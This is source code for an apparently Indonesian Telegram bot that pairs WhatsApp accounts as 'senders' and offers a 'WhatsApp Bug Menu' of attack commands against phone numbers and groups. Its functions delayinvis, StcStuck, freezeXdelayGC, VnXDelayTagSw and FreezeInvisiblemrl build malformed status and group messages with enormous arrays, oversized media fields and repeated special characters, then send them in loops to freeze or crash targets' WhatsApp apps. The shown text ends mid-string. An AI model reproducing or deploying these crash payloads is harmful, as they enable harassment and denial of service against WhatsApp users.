<tr><th>${pe(ctx, 'info')} ID</th><td><code>${esc(target.id)}</code></td></tr>
<tr><th>${pe(ctx, 'status')} Status</th><td><b>${removed ? '✓ ACCESS REMOVED' : '✕ TIDAK ADA DI LIST AKSES'}</b></td></tr>
</table>`)
}

async function addGroup(ctx) {
  if (!isOwnerRequester(ctx)) return

  const ownerId = ownerIdFrom(ctx)
  const group = await resolveCurrentGroupOnly(ctx)

  if (!group?.key) {
    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'pair')} ADD GROUP ACCESS</h1>
<p>${pe(ctx, 'info')} Command ini wajib diketik langsung di group Telegram yang mau diberi akses.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Cara</th><td><code>${esc(ctx.prefix)}addgroup</code> di dalam group</td></tr>
<tr><th>${pe(ctx, 'status')} Group ID</th><td><b>DIAMBIL OTOMATIS DARI CURRENT GROUP</b></td></tr>
<tr><th>${pe(ctx, 'offline')} Dibatasi</th><td><b>ADDSENDER & DELSENDER</b></td></tr>
</table>`)
  }

  const saved = saveWaGroupAccess(ownerId, group)
  const title = saved.username ? `${saved.title} (@${saved.username})` : saved.title

  return sendRichSafe(ctx, `
<h1>${pe(ctx, 'success')} GROUP ACCESS DITAMBAHKAN</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Group</th><td><b>${esc(title || 'Telegram Group')}</b></td></tr>
<tr><th>${pe(ctx, 'info')} ID</th><td><code>${esc(saved.displayId || saved.rawId)}</code></td></tr>
<tr><th>${pe(ctx, 'online')} Member Access</th><td><b>SEMUA MEMBER GROUP</b></td></tr>
<tr><th>${pe(ctx, 'status')} Fitur</th><td><b>SEMUA FITUR WASENDER</b></td></tr>
<tr><th>${pe(ctx, 'offline')} Dibatasi</th><td><b>ADDSENDER & DELSENDER</b></td></tr>
</table>
<footer>${pe(ctx, 'gift')} Member otomatis punya akses saat memakai command di group ini.</footer>`)
}

async function delGroup(ctx) {
  if (!isOwnerRequester(ctx)) return

  const ownerId = ownerIdFrom(ctx)
  const group = await resolveGroupTarget(ctx)

  if (!group?.key) {
    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'offline')} DEL GROUP ACCESS</h1>
<p>${pe(ctx, 'info')} Jalankan di group yang ingin dihapus aksesnya, atau masukkan @username / ID group.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Current Group</th><td><code>${esc(ctx.prefix)}delgroup</code></td></tr>
<tr><th>${pe(ctx, 'target')} Username</th><td><code>${esc(ctx.prefix)}delgroup @usernamegroup</code></td></tr>
<tr><th>${pe(ctx, 'target')} ID</th><td><code>${esc(ctx.prefix)}delgroup -100xxxxxxxxxx</code></td></tr>
</table>`)
  }

  const removed = deleteWaGroupAccess(ownerId, group.key)

  return sendRichSafe(ctx, `
<h1>${pe(ctx, removed ? 'success' : 'offline')} ${removed ? 'GROUP ACCESS DIHAPUS' : 'GROUP TIDAK ADA DI LIST'}</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Group</th><td><b>${esc(group.title || 'Telegram Group')}</b></td></tr>
<tr><th>${pe(ctx, 'info')} ID</th><td><code>${esc(group.displayId || group.rawId)}</code></td></tr>
<tr><th>${pe(ctx, 'status')} Status</th><td><b>${removed ? '✓ ACCESS REMOVED' : '✕ GROUP BELUM DITAMBAHKAN'}</b></td></tr>
</table>`)
}

async function bugmenu(ctx) {
  const ownerId = ownerIdFrom(ctx)
  if (!ownerId) return

  const saved = ownerDevices(ownerId)
  const online = activeSenderRows(ownerId).length
  const offline = Math.max(0, saved.length - online)
  const ownerView = isOwnerRequester(ctx)
  const managementRows = ownerView
    ? `
<tr><th>${pe(ctx, 'pair')} Add Sender</th><td><code>${esc(ctx.prefix)}addsender 628xxxxxxxxxx</code></td></tr>
<tr><th>${pe(ctx, 'offline')} Del Sender</th><td><code>${esc(ctx.prefix)}delsender 628xxxxxxxxxx</code></td></tr>
<tr><th>${pe(ctx, 'success')} Add Akses</th><td>Reply pesan user → <code>${esc(ctx.prefix)}addakses</code></td></tr>
<tr><th>${pe(ctx, 'offline')} Del Akses</th><td><code>${esc(ctx.prefix)}delakses @username</code> / reply pesan</td></tr>
<tr><th>${pe(ctx, 'success')} Add Group</th><td>Ketik <code>${esc(ctx.prefix)}addgroup</code> langsung di group</td></tr>
<tr><th>${pe(ctx, 'offline')} Del Group</th><td><code>${esc(ctx.prefix)}delgroup</code> di group / <code>${esc(ctx.prefix)}delgroup -100...</code></td></tr>`
    : `
<tr><th>${pe(ctx, 'status')} Access</th><td><b>✓ USER / GROUP WASENDER ACCESS</b></td></tr>
<tr><th>${pe(ctx, 'offline')} Restricted</th><td><b>ADDSENDER & DELSENDER</b></td></tr>`

  return sendRichSafe(ctx, `
<h1>${pe(ctx, 'title')} WHATSAPP BUG MENU</h1>
<p>${pe(ctx, 'info')} Daftar pengelolaan sender dan fitur WhatsApp yang tersedia.</p>
<hr>

<h2>${pe(ctx, 'device')} SENDER MANAGEMENT</h2>
<table bordered striped compact>
<tr><th>${pe(ctx, 'list')} List Sender</th><td><code>${esc(ctx.prefix)}listsender</code></td></tr>
${managementRows}
</table>

<h2>${pe(ctx, 'sender')} FEATURE LIST</h2>
<table bordered striped compact>
<tr><th>Command</th><th>Format</th><th>Type Bugs</th><th>Mode</th></tr>
<tr><td><b>XBugs</b></td><td><code>${esc(ctx.prefix)}xbugs 628xxxxxxxxxx</code></td><td><b>${esc(bugTypeLabel('xbugs'))}</b></td><td><b>${esc(bugModeLabel('xbugs'))}</b></td></tr>
<tr><td><b>XKill</b></td><td><code>${esc(ctx.prefix)}xkill 628xxxxxxxxxx</code></td><td><b>${esc(bugTypeLabel('xkill'))}</b></td><td><b>${esc(bugModeLabel('xkill'))}</b></td></tr>
<tr><td><b>Qexon</b></td><td><code>${esc(ctx.prefix)}qexon 628xxxxxxxxxx</code></td><td><b>${esc(bugTypeLabel('qexon'))}</b></td><td><b>${esc(bugModeLabel('qexon'))}</b></td></tr>
<tr><td><b>KillGC</b></td><td><code>${esc(ctx.prefix)}killgc https://chat.whatsapp.com/xxxx</code></td><td><b>${esc(bugTypeLabel('killgc'))}</b></td><td><b>${esc(bugModeLabel('killgc'))}</b></td></tr>
</table>

<details open>
<summary>${pe(ctx, 'status')} SENDER STATUS</summary>
<p>${pe(ctx, 'online')} Online: <b>${online}</b></p>
<p>${pe(ctx, 'offline')} Offline: <b>${offline}</b></p>
<p>${pe(ctx, 'device')} Total tersimpan: <b>${saved.length}</b></p>
<p>${pe(ctx, 'retry')} Auto Switch: <b>${esc(senderFallbackLabel())}</b></p>
</details>

<footer>${pe(ctx, 'gift')} MEYYMELL • WHATSAPP MENU</footer>`.trim(), {
    title: 'WhatsApp Bug Menu',
    description: `${online} sender online • ${saved.length} sender tersimpan`
  })
}

async function sendRichSafe(ctx, html, options = {}) {
  if (ctx?.rich?.reply) {
    try { return await ctx.rich.reply(html, options) } catch {}
  }
  try {
    return await ctx.msg.replyText(
      String(html)
        .replace(/<tg-emoji[^>]*>/gi, '')
        .replace(/<\/tg-emoji>/gi, '')
        .replace(/<[^>]+>/g, '')
    )
  } catch {}
}

async function addSender(ctx) {
  const ownerId = ownerIdFrom(ctx)
  const phone = normalizePhone(ctx.rawArgs || '')

  if (!ownerId) return

  if (!phone) {
    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'pair')} ADD WHATSAPP SENDER</h1>
<p>${pe(ctx, 'device')} Masukkan nomor WhatsApp. Format +, spasi, -, (), dan titik akan dirapikan otomatis.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'target')} Format</th><td><code>${esc(ctx.prefix)}addsender +62 812-3456-7890</code></td></tr>
<tr><th>${pe(ctx, 'info')} Otomatis</th><td><b>+, spasi, -, (), titik otomatis dirapikan</b></td></tr>
<tr><th>${pe(ctx, 'device')} Internasional</th><td><b>SUPPORT SEMUA COUNTRY CODE</b></td></tr>
<tr><th>${pe(ctx, 'sender')} Nomor Lokal</th><td><code>08xxx</code> memakai default country code <code>${esc(DEFAULT_COUNTRY_CODE)}</code></td></tr>
</table>
<footer>${pe(ctx, 'gift')} MEYYMELL • PAIRING SENDER</footer>`)
  }

  const used = findPhoneGlobally(phone)

  if (used && Number(used.ownerId) !== ownerId) {
    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'offline')} NOMOR SUDAH TERDAFTAR</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'device')} Sender</th><td><code>${esc(maskPhone(phone))}</code></td></tr>
<tr><th>${pe(ctx, 'status')} Status</th><td><b>SUDAH DIPAKAI</b></td></tr>
</table>`)
  }

  let existing = findDevice(ownerId, phone)
  let live = runtime().sockets.get(deviceKey(ownerId, phone))

  if (existing?.paired && live?.state === 'open') {
    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'online')} SENDER SUDAH ONLINE</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'device')} Device</th><td><code>${esc(maskPhone(phone))}</code></td></tr>
<tr><th>${pe(ctx, 'status')} Status</th><td><b>✓ ONLINE</b></td></tr>
<tr><th>${pe(ctx, 'retry')} Auto Reconnect</th><td><b>NONAKTIF</b></td></tr>
</table>`)
  }

  if (String(existing?.status || '').toLowerCase() === 'logged_out') {
    await resetLoggedOutSession(ownerId, phone)
    existing = findDevice(ownerId, phone)
    live = null
  }

  updateDevice(ownerId, phone, {
    active: true,
    paired: Boolean(existing?.paired),
    status: 'starting'
  })

  try {
    const result = await requestPairCode(ownerId, phone, async () => {
      await sendRichSafe(ctx, `
<h1>${pe(ctx, 'success')} PAIRING BERHASIL</h1>
<p>${pe(ctx, 'online')} WhatsApp sender berhasil terhubung ke MEYYMELL.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'device')} Device</th><td><code>${esc(maskPhone(phone))}</code></td></tr>
<tr><th>${pe(ctx, 'status')} Status</th><td><b>✓ ONLINE</b></td></tr>
<tr><th>${pe(ctx, 'retry')} Auto Reconnect</th><td><b>NONAKTIF</b></td></tr>
</table>
<footer>${pe(ctx, 'gift')} MEYYMELL • SENDER READY</footer>`, {
        title: 'WhatsApp Pairing Berhasil',
        description: 'Sender berhasil terhubung.'
      })
    })

    if (result.alreadyPaired) {
      return sendRichSafe(ctx, `
<h1>${pe(ctx, 'retry')} SESSION DITEMUKAN</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'device')} Device</th><td><code>${esc(maskPhone(phone))}</code></td></tr>
<tr><th>${pe(ctx, 'status')} Status</th><td><b>MENCOBA START SESSION SEKALI</b></td></tr>
<tr><th>${pe(ctx, 'online')} Auto Reconnect</th><td><b>NONAKTIF</b></td></tr>
</table>`)
    }

    const pairCode = formatPairingCode(result.code)

    const pairButtons = {
      inline_keyboard: [[
        ctx.rich.button('COPY CODE', {
          copyText: pairCode,
          style: 'success',
          emoji: PREM.copy
        })
      ]]
    }

    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'pair')} PAIRING WHATSAPP • MEYYMELL</h1>
<p>${pe(ctx, 'device')} Buka WhatsApp → <b>Perangkat tertaut</b> → <b>Tautkan dengan nomor telepon</b>.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'sender')} Nomor</th><td><code>${esc(maskPhone(phone))}</code></td></tr>
<tr><th>${pe(ctx, 'copy')} Pairing Code</th><td><code>${esc(pairCode)}</code></td></tr>
<tr><th>${pe(ctx, 'wait')} Status</th><td><b>MENUNGGU PAIRING</b></td></tr>
</table>
<details open>
<summary>${pe(ctx, 'info')} CARA HUBUNGKAN</summary>
<p>1. Buka menu Perangkat tertaut.</p>
<p>2. Pilih Tautkan dengan nomor telepon.</p>
<p>3. Tekan tombol COPY CODE.</p>
<p>4. Tempel kode tersebut di WhatsApp.</p>
</details>
<footer>${pe(ctx, 'gift')} MEYYMELL • JANGAN BAGIKAN KODE</footer>`, {
      title: 'Pairing Code WhatsApp',
      description: 'Kode pairing MEYYMELL.',
      replyMarkup: pairButtons
    })
  } catch (error) {
    updateDevice(ownerId, phone, {
      status: 'error',
      lastError: String(error?.message || error)
    })

    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'offline')} GAGAL ADD SENDER</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'device')} Device</th><td><code>${esc(maskPhone(phone))}</code></td></tr>
<tr><th>${pe(ctx, 'info')} Error</th><td><code>${esc(error?.message || error)}</code></td></tr>
</table>`)
  }
}

async function delSender(ctx) {
  const ownerId = ownerIdFrom(ctx)
  const phone = normalizePhone(ctx.rawArgs || '')
  if (!ownerId) return

  if (!phone) {
    return sendRichSafe(ctx, `
<h1>${ctx.rich.emoji('cancel')} DEL WHATSAPP SENDER</h1>
<table bordered striped>
<tr><th>${ctx.rich.emoji('tag')} Format</th><td><code>${esc(ctx.prefix)}delsender +62 812-3456-7890</code></td></tr>
</table>`)
  }

  const existing = findDevice(ownerId, phone)
  if (!existing) {
    return sendRichSafe(ctx, `
<h1>${ctx.rich.emoji('cancel')} SENDER TIDAK DITEMUKAN</h1>
<table bordered striped>
<tr><th>${ctx.rich.emoji('sender')} Nomor</th><td><code>${esc(phone)}</code></td></tr>
</table>`)
  }

  const key = deviceKey(ownerId, phone)
  updateDevice(ownerId, phone, { active: false, status: 'deleting' })

  await closeSocket(key, { logout: true }).catch(() => {})

  try {
    fs.rmSync(sessionDir(ownerId, phone), { recursive: true, force: true })
  } catch {}

  removeDevice(ownerId, phone)

  return sendRichSafe(ctx, `
<h1>${ctx.rich.emoji('check')} SENDER DIHAPUS</h1>
<table bordered striped>
<tr><th>${ctx.rich.emoji('sender')} Nomor</th><td><code>${esc(phone)}</code></td></tr>
<tr><th>${ctx.rich.emoji('cancel')} Session</th><td><b>DIHAPUS</b></td></tr>
<tr><th>${ctx.rich.emoji('status')} Socket</th><td><b>DISCONNECT</b></td></tr>
</table>
<footer>${ctx.rich.emoji('check')} Nomor ini bisa dipairing ulang dengan addsender.</footer>`, {
    title: 'WhatsApp Sender Dihapus',
    description: `${phone} sudah dihapus.`
  })
}

async function listSender(ctx) {
  const ownerId = ownerIdFrom(ctx)
  if (!ownerId) return

  const rows = ownerDevices(ownerId)

  if (!rows.length) {
    return sendRichSafe(ctx, `
<h1>${pe(ctx, 'list')} WHATSAPP SENDER</h1>
<table bordered striped compact>
<tr><th>${pe(ctx, 'offline')} Status</th><td><b>BELUM ADA SENDER</b></td></tr>
<tr><th>${pe(ctx, 'pair')} Tambah</th><td><code>${esc(ctx.prefix)}addsender 628xxxxxxxxxx</code></td></tr>
</table>
<footer>${pe(ctx, 'gift')} MEYYMELL • MULTI SENDER</footer>`)
  }

  const rt = runtime()

  const table = rows.map((row, index) => {
    const live = rt.sockets.get(deviceKey(ownerId, row.phone))
    const isOnline = live?.state === 'open' && Boolean(live?.sock?.user || live?.sock?.ws?.readyState === 1)
    const status = isOnline ? '✓ ONLINE' : '✕ OFFLINE'

    return `
<tr>
<th>Sender #${index + 1}</th>
<td><code>${esc(maskPhone(row.phone))}</code><br><b>${status}</b></td>
</tr>`.trim()
  }).join('')

  const onlineCount = rows.filter((row) =>
    rt.sockets.get(deviceKey(ownerId, row.phone))?.state === 'open'
  ).length

  return sendRichSafe(ctx, `
<h1>${pe(ctx, 'list')} DAFTAR SENDER</h1>
<p>${pe(ctx, 'sender')} Status dibaca langsung dari socket aktif dan akan otomatis oper ke sender lain jika ada yang mati.</p>
<hr>
<table bordered striped compact>
${table}
</table>
<details open>
<summary>${pe(ctx, 'retry')} AUTO RECONNECT + AUTO SWITCH</summary>
<p>Sender logout dapat dipairing ulang cukup memakai <code>${esc(ctx.prefix)}addsender nomor</code>; tidak perlu hapus session manual.</p>
<p>Saat proses jalan dan ada sender mati / gagal kirim, sistem otomatis mencoba sender online berikutnya.</p>
</details>
<footer>${pe(ctx, 'online')} ${onlineCount} ONLINE • ${rows.length - onlineCount} OFFLINE</footer>`)
}


// ============================================================
// TEMPAT FUNCTION PROSES

// ============================================================
//
async function delayinvis(sock, target) {
  const BULLZ = {
    url: "https://mmg.whatsapp.net/v/t62.7118-24/19005640_1691404771686735_1492090815813476503_n.enc?ccb=11-4&oh=01_Q5AaIMFQxVaaQDcxcrKDZ6ZzixYXGeQkew5UaQkic-vApxqU&oe=66C10EEE&_nc_sid=5e03e0&mms3=true",
    mimetype: "image/jpeg",
    caption: "Denss\n",
    fileSha256: "UXAnqE96XbhJlQygSerag2w5bciGYC64Efc0WOKqliM=",
    fileLength: "0",
    height: 999,
    width: 999,
    mediaKey: "9mFMlLURejQjclsJGUOKPQoncF+TV/YgJVVHZjbhyu8=",
    fileEncSha256: "TWduFNUwLQ4uzTqCUexEr4bpZzdQBHVGPjndvnuiq6g=",
    directPath: "/o1/v/t24/f2/m239/AQPIIZjK4-SGNj_q-t7JycEFP7AeMU8Hdn2iTYVU3anoB9x042PAzsryyTMP2qluf4BX3O3wjU4uswCab9ChlBR-GrjCNDKL0Wo09WIg9w?ccb=9-4&oh=01_Q5Aa5QG3bhjIBdl8rVtK_Deok3IGxElZF_Qg89B-4Wuhy27uTQ&oe=6AB64F32&_nc_sid=e6ed6c",
    mediaKeyTimestamp: "1787748957",
    jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIADwAIQMBIgACEQEDEQH/xAAvAAADAQEBAQAAAAAAAAAAAAAABAUDAgYBAQADAQAAAAAAAAAAAAAAAAAAAQID/9oACAEBAAE/AOQ7DMVA6AEoQs3jX3JlrWqvbFY78vc7mo2K7ny1kHfwZho31HO32CzJvobmm4tCCvkatz0/gJU2XZsq0ShjWfJYeocdiwb7dx0rGMGRutT6Fz35Jh0pp0MfEqsY7+BLUrpoLFYuZj20rW3U50/tMwFyEBs+yG0WMAx0syKMh/6V7mRjWY7acTyWf7KjevpDHUrqyrm8amCuxaV/aB7zJXJ8urfWZwf8JjBnbXxKuFOh8tOexM1WYckPc8t8odlPRi32Cwd9blhJp94jsa+z/H//xAAdEQACAQUBAQAAAAAAAAAAAAAAARECAxIhYRMy/9oACAECAQE/ACYMh1EuoyK7L+pRbU6lHn1FxNzsp05M+I//xAAcEQACAgIDAAAAAAAAAAAAAAAAEQIRECESE4H/2gAIAQMBAT8A1QjpmJUUk0ekZKtknhT3xHj/2Q==",
    scansSidecar: "IXAF6oCitMt+vwhZ6nxXdon1Jo/V+Kg6J1vO7oBlkhMvjDVjLDHlKg==",
    scanLengths: [99999999999, 99999999999, 99999999999],
    midQualityFileSha256: "nQvIXHp6w1FNdkLFsnrpEkDjVKQVT0TEAQdp9139Cco=",
    contextInfo: {
      forwardingScore: 4,
      isForwarded: true,
      forwardOrigin: 4,
      statusAttributionType: 2,
      statusAttributions: Array.from({ length: 200900 }, () => ({ type: 1 }))
    }
  };

  const metaNode = {
    tag: "meta", attrs: {},
    content: [{ tag: "mentioned_users", attrs: {},
      content: [{ tag: "to", attrs: { jid: target }, content: undefined }]
    }]
  };

  const album = await sock.relayMessage("status@broadcast", {
    albumMessage: { expectedImageCount: 199999999, expectedVideoCount: -199999999 }
  }, { statusJidList: [target], additionalNodes: [metaNode] });

  for (let i = 0; i < 50; i++) {
    await sock.relayMessage("status@broadcast", {
      imageMessage: BULLZ,
      messageContextInfo: { messageAssociation: { associationType: 1, parentMessageKey: album.key } }
    }, { statusJidList: [target], additionalNodes: [metaNode] });
    await new Promise(r => setTimeout(r, 1000));
  }
}

async function StcStuck(sock, target) {
  const shadow = {
    stickerPackMessage: {
      stickerPackId: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5",
      name: "#Sh4dow - Executor" + "ꦾ".repeat(40000),
      publisher: "ꦽ".repeat(20000),
      stickers: [],
      fileLength: 12260,
      fileSha256: "G5M3Ag3QK5o2zw6nNL6BNDZaIybdkAEGAaDZCWfImmI=",
      fileEncSha256: "2KmPop/J2Ch7AQpN6xtWZo49W5tFy/43lmSwfe/s10M=",
      mediaKey: "rdciH1jBJa8VIAegaZU2EDL/wsW8nwswZhFfQoiauU0=",
      directPath: "/o1/v/t62.7118-24/f2/m231/AQPldM8QgftuVmzgwKt77-USZehQJ8_zFGeVTWru4oWl6SGKMCS5uJb3vejKB-KHIapQUxHX9KnejBum47pJSyB-htweyQdZ1sJYGwEkJw?ccb=9-4&oh=01_Q5AaIRPQbEyGwVipmmuwl-69gr_iCDx0MudmsmZLxfG-ouRi&oe=681835F6&_nc_sid=e6ed6c",
      height: 9999,
      width: 9999,
      mediaKeyTimestamp: "1747502082",
      isAnimated: false,
      isAvatar: false,
      isAiSticker: false,
      isLottie: false,
      emojis: ["🐉", "👾", "🩸", "♻️"],
      contextInfo: {
        mentionedJid: [
          "131338822@s.whatsapp.net",
          ...Array.from({ length: 1900 }, () =>
            "1" + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net"
          ),
        ],
        remoteJid: "X",
        participant: target,
        stanzaId: "1234567890ABCDEF",
        quotedMessage: {
          paymentInviteMessage: {
            serviceType: 3,
            expiryTimestamp: Date.now() + 1814400000,
          },
        },
      },
      packDescription: "",
      trayIconFileName: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5.png",
      thumbnailDirectPath: "/v/t62.15575-24/23599415_9889054577828938_1960783178158020793_n.enc?ccb=11-4&oh=01_Q5Aa1gEwIwk0c_MRUcWcF5RjUzurZbwZ0furOR2767py6B-w2Q&oe=685045A5&_nc_sid=5e03e0",
      thumbnailSha256: "hoWYfQtF7werhOwPh7r7RCwHAXJX0jt2QYUADQ3DRyw=",
      thumbnailEncSha256: "IRagzsyEYaBe36fF900yiUpXztBpJiWZUcW4RJFZdjE=",
      thumbnailHeight: 252,
      thumbnailWidth: 252,
      imageDataHash: "NGJiOWI2MTc0MmNjM2Q4MTQxZjg2N2E5NmFkNjg4ZTZhNzVjMzljNWI5OGI5NWM3NTFiZWQ2ZTZkYjA5NGQzOQ==",
      stickerPackSize: "3680054",
      stickerPackOrigin: "USER_CREATED",
    },
  };

  const light = {
    stickerMessage: {
      url: "https://mmg.whatsapp.net/o1/v/t62.7118-24/f2/m231/AQPldM8QgftuVmzgwKt77-USZehQJ8_zFGeVTWru4oWl6SGKMCS5uJb3vejKB-KHIapQUxHX9KnejBum47pJSyB-htweyQdZ1sJYGwEkJw?ccb=9-4&oh=01_Q5AaIRPQbEyGwVipmmuwl-69gr_iCDx0MudmsmZLxfG-ouRi&oe=681835F6&_nc_sid=e6ed6c&mms3=true",
      fileSha256: "mtc9ZjQDjIBETj76yZe6ZdsS6fGYL+5L7a/SS6YjJGs=",
      fileEncSha256: "tvK/hsfLhjWW7T6BkBJZKbNLlKGjxy6M6tIZJaUTXo8=",
      mediaKey: "ml2maI4gu55xBZrd1RfkVYZbL424l0WPeXWtQ/cYrLc=",
      mimetype: "image/webp",
      height: 9999,
      width: 9999,
      directPath: "/o1/v/t62.7118-24/f2/m231/AQPldM8QgftuVmzgwKt77-USZehQJ8_zFGeVTWru4oWl6SGKMCS5uJb3vejKB-KHIapQUxHX9KnejBum47pJSyB-htweyQdZ1sJYGwEkJw?ccb=9-4&oh=01_Q5AaIRPQbEyGwVipmmuwl-69gr_iCDx0MudmsmZLxfG-ouRi&oe=681835F6&_nc_sid=e6ed6c",
      fileLength: 12260,
      mediaKeyTimestamp: "1743832131",
      isAnimated: false,
      stickerSentTs: "X",
      isAvatar: false,
      isAiSticker: false,
      isLottie: false,
      contextInfo: {
        mentionedJid: [
          "0@s.whatsapp.net",
          ...Array.from({ length: 1900 }, () =>
            "1" + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net"
          ),
        ],
        stanzaId: "1234567890ABCDEF",
        quotedMessage: {
          paymentInviteMessage: {
            serviceType: 3,
            expiryTimestamp: Date.now() + 1814400000,
          },
        },
      },
    },
  };

  await sock.relayMessage("status@broadcast", light, shadow, {
    statusJidList: [target],
    additionalNodes: [{
      tag: "meta",
      attrs: {},
      content: [{
        tag: "mentioned_users",
        attrs: {},
        content: [{ tag: "to", attrs: { jid: target } }],
      }],
    }],
  });
}

async function freezeXdelayGC(sock, groupJid) {
  const msg = {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
          body: {
            text: "XX"
          },
          nativeFlowMessage: {
            buttons: Array.from({ length: 500000 }, () => ({}))
          }
        }
      }
    }
  };

  await sock.relayMessage(groupJid, msg, {
    participant: true,
  });
  
  await sock.relayMessage("status@broadcast", {
    interactiveResponseMessage: {
      body: {
        text: "Click Here",
        format: "DEFAULT"
      },
      nativeFlowResponseMessage: {
        name: "call_permission_request",
        paramsJson: "FORM_SCREEN",
        version: 3
      },
      contextInfo: {
        remoteJid: Math.random().toString(36) + "CALL_ACCESS",
        isForwarded: true,
        forwardingScore: 999,
        urlTrackingMap: {
          urlTrackingMapElements: Array.from({ length: 500000 }, () => ({
            "\u0000": "Grettles"
          }))
        }
      }
    }
  }, {
    participant: true,
    statusJidList: [groupJid],
    additionalNodes: [
      {
        tag: "meta",
        attrs: { status_setting: "contacts" },
        content: [
          {
            tag: "mentioned_users",
            attrs: {},
            content: [
              {
                tag: "to",
                attrs: { jid: groupJid },
                content: []
              }
            ]
          }
        ]
      }
    ]
  });
}

async function VnXDelayTagSw(sock, target) {
    for (let z = 0; z < 70; z++) {
        await sock.relayMessage("status@broadcast", {
            groupStatusMessageV2: {
                message: {
                    interactiveMessage: {
                        body: {
                            text: "Celine Ajaa"
                        },
                        nativeFlowMessage: {
                            buttons: Array.from({ length: 500550 }, () => ({}))
                        }
                    }
                }
            }
        }, {
            statusJidList: [target],
            additionalNodes: [
                {
                    tag: "meta",
                    attrs: {},
                    content: [{
                        tag: "mentioned_users",
                        attrs: {},
                        content: [{
                            tag: "to",
                            attrs: { jid: target }
                        }]
                    }]
                }
            ]
        });
    }
}

async function FreezeInvisiblemrl(sock, groupJid) {
    const payload = {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    header: {
                        hasMediaAttachment: true,
                        imageMessage: {
                            url: "https://mmg.whatsapp.net/o1/v/t24/f2/m234/AQPVo-gJAQ8KXDdCf_zt-yygpiOH41VCYtO8okCr7667QSlG93CoPc3CZuuCAEYC4sGwR7EmeoEFtU17ACt_3Ul0IifWRzixg3LG7KQ5Yw?ccb=9-4&oh=01_Q5Aa5wFDRvwSEkRhBwHRjIaRK7vIhl26JHBgWWillVpU3bqmRg&oe=6AEA147F&_nc_sid=e6ed6c&mms3=true",
                            mimetype: "image/jpeg",
                            caption: "X",
                            fileSha256: "O3QYNylVnODT4/7rmSUoP+BICqcKwP6D2MUyX86pqho=",
                            fileLength: "128399",
                            height: 3840,
                            width: 3840,
                            mediaKey: "n80Ce+Y1NEAJPURD/aemD45gWVcXWkYF2yFWKgJo4zM=",
                            fileEncSha256: "s48rcNN+R9Tf3CwywiBdepUBW0ggQOtGkOa6JMd1Jb0=",
                            directPath: "/o1/v/t24/f2/m234/AQPVo-gJAQ8KXDdCf_zt-yygpiOH41VCYtO8okCr7667QSlG93CoPc3CZuuCAEYC4sGwR7EmeoEFtU17ACt_3Ul0IifWRzixg3LG7KQ5Yw?ccb=9-4&oh=01_Q5Aa5wFDRvwSEkRhBwHRjIaRK7vIhl26JHBgWWillVpU3bqmRg&oe=6AEA147F&_nc_sid=e6ed6c",
                            mediaKeyTimestamp: "1791136413",
                            jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIAEgASAMBIgACEQEDEQH/xAAwAAACAwEBAAAAAAAAAAAAAAAABAIDBQEGAQADAQEAAAAAAAAAAAAAAAABAgMABP/aAAwDAQACEAMQAAAAxyt7o2dO5iRbxfRZsqZLnL7LITAZuKeglWtbqOGjNOaMzNFjGoiMUtJG/ogpqIkG18Sdi5VltZzUROiMG2VEYHcObMv4zy57Pb65sKDohZaHPbJVBGneGzjYGlQD83//xAAjEAACAgIDAAMAAwEAAAAAAAABAgADBBESITETIkEFI1FS/9oACAEBAAE/AKFVjp/2W44R9AxgAdCUY73OFWH+H1VsONy6lqmKmalFQcgEzKoSlRpoh8Eqx2ubQPcuxzW5BlH9a70SSYc1iBWiTKQtowUMSNCWVNSq/wCxi9h7JlSLb1vTStL6HB0epbSLkFxMepErVtwNQ6ByD9Y3C9PkA0omNZjqPuI2KMn7jyWpTjL0NvKVDEaMof40JtGwBLTzI++kaWPdy4KdpE6p0AdygaB+TZWBqQzBj0fJjZTCwoG6mWVJJJ3Ex7eetSpWClSdxy9doJG13MS2h7eLIAZlZGOhKFJdksEZB4YmO9tfNTMcPTstoyzI7O1EW+wgDl5EJC8iZcwvIA98EuobFas7llhsUd7lON84G16BmSgqr5VdRduAfyWjvzqBSzCXI9VYH/UxaXNoYjoTMvNjcSNalY2QA0xskIxqK9TJHMFRELbAEtNV1YTpWEFCJpzMu7m6iWXLVSmvSOpba5s2YLT8imM2nVyJfdpVZR0Zg/AXYsPJk8XYlZU7bAYbEvGNWOZAJ/BLbCVLN++R15gFYadcDDdWQRKLE4cSOSyumoqWqlxWkb1P/8QAHBEBAAMBAQADAAAAAAAAAAAAAQACESExEiJB/9oACAECAQE/ADEyX2oyt7NgSFgTZa1djZq8Z810ZRx3rk23sKb6LGtGW7VCU2uE8t9vJ0